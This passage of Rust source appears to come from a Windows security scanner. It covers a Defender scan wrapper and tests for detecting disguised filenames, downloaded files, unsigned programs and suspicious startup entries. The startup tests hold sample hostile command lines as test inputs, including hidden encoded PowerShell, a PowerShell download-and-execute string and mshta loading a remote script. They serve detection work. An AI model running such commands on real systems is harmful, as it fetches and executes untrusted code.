            let p = if p.len() > 3 { p.trim_end_matches('\\') } else { p };
            cmd.args(["-Scan", "-ScanType", "3", "-File", p]);
        }
    }
    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => return fail(format!("Couldn't start Defender's scanner: {e}")),
    };
    let mut so = child.stdout.take();
    let mut se = child.stderr.take();
    let reader = std::thread::spawn(move || {
        let mut buf = vec![];
        if let Some(s) = so.as_mut() { let _ = s.read_to_end(&mut buf); }
        if let Some(s) = se.as_mut() { let _ = s.read_to_end(&mut buf); }
        buf
    });
    let status = loop {
        if cancel.load(Ordering::Relaxed) {
            let _ = child.kill();
            let _ = child.wait();
            let _ = reader.join();
            return ScanOutcome { ok: false, code: -1, threats: vec![], output: String::new(), cancelled: true };
        }
        match child.try_wait() {
            Ok(Some(s)) => break s,
            Ok(None) => std::thread::sleep(Duration::from_millis(300)),
            Err(e) => return fail(e.to_string()),
        }
    };
    let output = rules::decode(&reader.join().unwrap_or_default());
    let code = status.code().unwrap_or(-1);
    let threats = parse_scan_output(&output);
    ScanOutcome { ok: code == 0 || code == 2 || !threats.is_empty(), code, threats, output: output.trim().to_string(), cancelled: false }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn levels(f: &[Flag]) -> Vec<&'static str> {
        f.iter().map(|x| x.level).collect()
    }

    #[test]
    fn name_tricks() {
        assert_eq!(levels(&name_flags("invoice.pdf.exe")), vec![HIGH]);
        assert_eq!(levels(&name_flags("Photo.JPG.lnk")), vec![HIGH]);
        assert_eq!(levels(&name_flags("statement.pdf          .scr")).len(), 2); // fake type + padding
        assert_eq!(levels(&name_flags("report      .exe")), vec![HIGH]);
        assert_eq!(levels(&name_flags("invoice\u{202E}fdp.exe")), vec![HIGH]);
        assert!(name_flags("invoice.pdf").is_empty());
        assert!(name_flags("setup.exe").is_empty());
        assert!(name_flags("my.app.v2.exe").is_empty());
        assert!(name_flags("archive.tar.gz").is_empty());
        assert!(name_flags("notes.txt.bak").is_empty());
    }

    #[test]
    fn zone_identifier() {
        let m = parse_zone("[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://mail.example.com/\r\nHostUrl=https://cdn.example.com/a.exe\r\n").unwrap();
        assert_eq!(m.zone, 3);
        assert!(m.from_internet());
        assert_eq!(m.host, "https://cdn.example.com/a.exe");
        assert_eq!(m.referrer, "https://mail.example.com/");
        assert!(!parse_zone("[ZoneTransfer]\nZoneId=2\n").unwrap().from_internet());
        assert!(parse_zone("nothing here").is_none());
    }

    #[test]
    fn reads_a_real_download_mark() {
        let t = tempfile::tempdir().unwrap();
        let f = t.path().join("tool.exe");
        std::fs::write(&f, b"MZ").unwrap();
        let p = f.to_string_lossy().to_string();
        assert!(mark_of_web(&p).is_none());
        std::fs::write(format!("{p}:Zone.Identifier"), "[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://example.com/tool.exe\r\n").unwrap();
        let m = mark_of_web(&p).unwrap();
        assert!(m.from_internet());
        assert_eq!(m.host, "https://example.com/tool.exe");
    }

    #[test]
    fn file_rules() {
        let web = Motw { zone: 3, host: "https://x.example/".into(), referrer: String::new() };
        let unsigned = Sig { status: "NotSigned".into(), signer: String::new() };
        let signed = Sig { status: "Valid".into(), signer: "Example Ltd".into() };
        let broken = Sig { status: "HashMismatch".into(), signer: String::new() };
        // scripts
        assert_eq!(top_level(&file_flags("invoice.js", Place::Downloads, true, Some(&web), None)), MEDIUM);
        assert!(file_flags("app.js", Place::Downloads, true, None, None).is_empty()); // plain .js, not downloaded
        assert!(file_flags("app.js", Place::Downloads, false, Some(&web), None).is_empty()); // deep inside a project
        assert_eq!(top_level(&file_flags("run.vbs", Place::Desktop, true, None, None)), MEDIUM);
        assert_eq!(top_level(&file_flags("doc.hta", Place::Attachments, true, None, None)), MEDIUM);
        // shortcuts: normal on the desktop, odd when downloaded
        assert!(file_flags("Chrome.lnk", Place::Desktop, true, None, None).is_empty());
        assert_eq!(top_level(&file_flags("Invoice.lnk", Place::Downloads, true, None, None)), MEDIUM);
        // programs
        assert!(file_flags("setup.exe", Place::Downloads, true, Some(&web), Some(&signed)).is_empty());
        assert_eq!(top_level(&file_flags("setup.exe", Place::Downloads, true, Some(&web), Some(&unsigned))), MEDIUM);
        assert_eq!(top_level(&file_flags("mytool.exe", Place::Downloads, true, None, Some(&unsigned))), LOW);
        assert!(file_flags("mytool.exe", Place::Downloads, false, None, Some(&unsigned)).is_empty());
        assert!(file_flags("build.exe", Place::Documents, true, None, Some(&unsigned)).is_empty());
        assert_eq!(top_level(&file_flags("setup.exe", Place::Downloads, false, Some(&web), Some(&broken))), HIGH);
        // name tricks win wherever they are
        assert_eq!(top_level(&file_flags("scan.pdf.exe", Place::Documents, false, None, Some(&signed))), HIGH);
        assert!(file_flags("esnext.iterator.zip.js", Place::Desktop, false, None, None).is_empty()); // library file deep in a project
        assert_eq!(top_level(&file_flags("invoice.pdf.js", Place::Downloads, true, None, None)), HIGH);
        // documents and disk images
        assert_eq!(top_level(&file_flags("budget.xlsm", Place::Downloads, true, Some(&web), None)), MEDIUM);
        assert!(file_flags("budget.xlsm", Place::Documents, true, None, None).is_empty());
        assert_eq!(top_level(&file_flags("Win11.iso", Place::Downloads, true, Some(&web), None)), LOW);
    }

    #[test]
    fn commands_split() {
        assert_eq!(split_command(r#""C:\Program Files\App\app.exe" --min"#), (r"C:\Program Files\App\app.exe".into(), "--min".into()));
        assert_eq!(split_command(r"C:\Windows\system32\ctfmon.exe"), (r"C:\Windows\system32\ctfmon.exe".into(), String::new()));
        assert_eq!(split_command(r"C:\Program Files\App\app.exe /background"), (r"C:\Program Files\App\app.exe".into(), "/background".into()));
        assert_eq!(split_command("rundll32.exe shell32.dll,Control_RunDLL"), ("rundll32.exe".into(), "shell32.dll,Control_RunDLL".into()));
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("My Tools");
        std::fs::create_dir(&dir).unwrap();
        let tool = dir.join("helper");
        std::fs::write(&tool, b"x").unwrap();
        let cmd = format!("{} --quiet", tool.to_string_lossy());
        assert_eq!(split_command(&cmd).0, tool.to_string_lossy());
    }

    #[test]
    fn programs_resolve() {
        let env = Env::system();
        let ps = resolve_program("powershell.exe", env);
        assert!(ps.to_lowercase().ends_with(r"\powershell.exe") && ps.contains('\\'), "{ps}");
        assert!(resolve_program("cmd", env).to_lowercase().ends_with(r"system32\cmd.exe"));
        assert!(resolve_program(r"%SystemRoot%\explorer.exe", env).to_lowercase().ends_with(r"windows\explorer.exe"));
    }

    #[test]
    fn startup_rules() {
        let env = Env::from_pairs(&[("SystemRoot", r"C:\Windows"), ("SystemDrive", "C:"), ("TEMP", r"C:\Users\Ann\AppData\Local\Temp"),
            ("USERPROFILE", r"C:\Users\Ann"), ("ProgramData", r"C:\ProgramData"), ("APPDATA", r"C:\Users\Ann\AppData\Roaming")]);
        let ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        assert_eq!(top_level(&startup_flags(ps, "-nop -w hidden -enc SQBFAFgA", true, &env)), HIGH);
        assert_eq!(top_level(&startup_flags(ps, "-c iex (New-Object Net.WebClient).DownloadString('http://x')", true, &env)), HIGH);
        assert_eq!(top_level(&startup_flags(ps, r"-File C:\Tools\backup.ps1", true, &env)), MEDIUM);
        assert_eq!(top_level(&startup_flags(r"C:\Windows\System32\mshta.exe", "http://x.example/a.hta", true, &env)), HIGH);
        assert_eq!(top_level(&startup_flags(r"C:\Users\Ann\AppData\Roaming\svchost.exe", "", true, &env)), HIGH);
        assert_eq!(top_level(&startup_flags(r"C:\Users\Ann\AppData\Local\Temp\x\upd.exe", "", true, &env)), MEDIUM);
        assert_eq!(top_level(&startup_flags(r"C:\Users\Ann\AppData\Roaming\upd.exe", "", true, &env)), MEDIUM);
        assert_eq!(top_level(&startup_flags(r"C:\Program Files\App\app.exe", "--min", false, &env)), LOW);
        assert!(startup_flags(r"C:\Program Files\App\app.exe", "--min", true, &env).is_empty());
        assert!(startup_flags(r"C:\Users\Ann\AppData\Local\Programs\App\app.exe", "", true, &env).is_empty());
        assert!(startup_flags(r"C:\Windows\System32\ctfmon.exe", "", true, &env).is_empty());
        let cmd = r"C:\Windows\system32\cmd.exe";
        assert!(startup_flags(cmd, r#"/q /c del /q "C:\Program Files\Microsoft OneDrive\Update\OneDriveSetup.exe""#, true, &env).is_empty());
        assert_eq!(top_level(&startup_flags(cmd, r#"/c del x.tmp & start C:\x\run.exe"#, true, &env)), MEDIUM);
        assert_eq!(top_level(&startup_flags(cmd, r"/c C:\Tools\start.bat", true, &env)), MEDIUM);
    }

    #[test]
    fn scan_output() {
        let text = "Scan starting...\nScan finished.\nScanning C:\\x found 1 threats.\n\n<===========================LIST OF DETECTED THREATS==========================>\n----------------------------- Threat information ------------------------------\nThreat                  : Virus:DOS/EICAR_Test_File\nResources               : 1 total\n    file                : C:\\x\\eicar.com\n";
        assert_eq!(parse_scan_output(text), vec!["Virus:DOS/EICAR_Test_File".to_string()]);
        assert!(parse_scan_output("Scan starting...\nScan finished.\nScanning C:\\x found no threats.").is_empty());
    }

    #[test]
    fn windows_signature_check() {
        let env = Env::system();
        let explorer = rules::join(&env.or("SystemRoot", r"C:\Windows"), "explorer.exe");
        let s = signatures(&[explorer.clone()]);
        let sig = s.get(&explorer.to_lowercase()).expect("a result for explorer.exe");
        assert_eq!(sig.status, "Valid");
        assert!(sig.signer.contains("Microsoft"), "{}", sig.signer);
    }
}
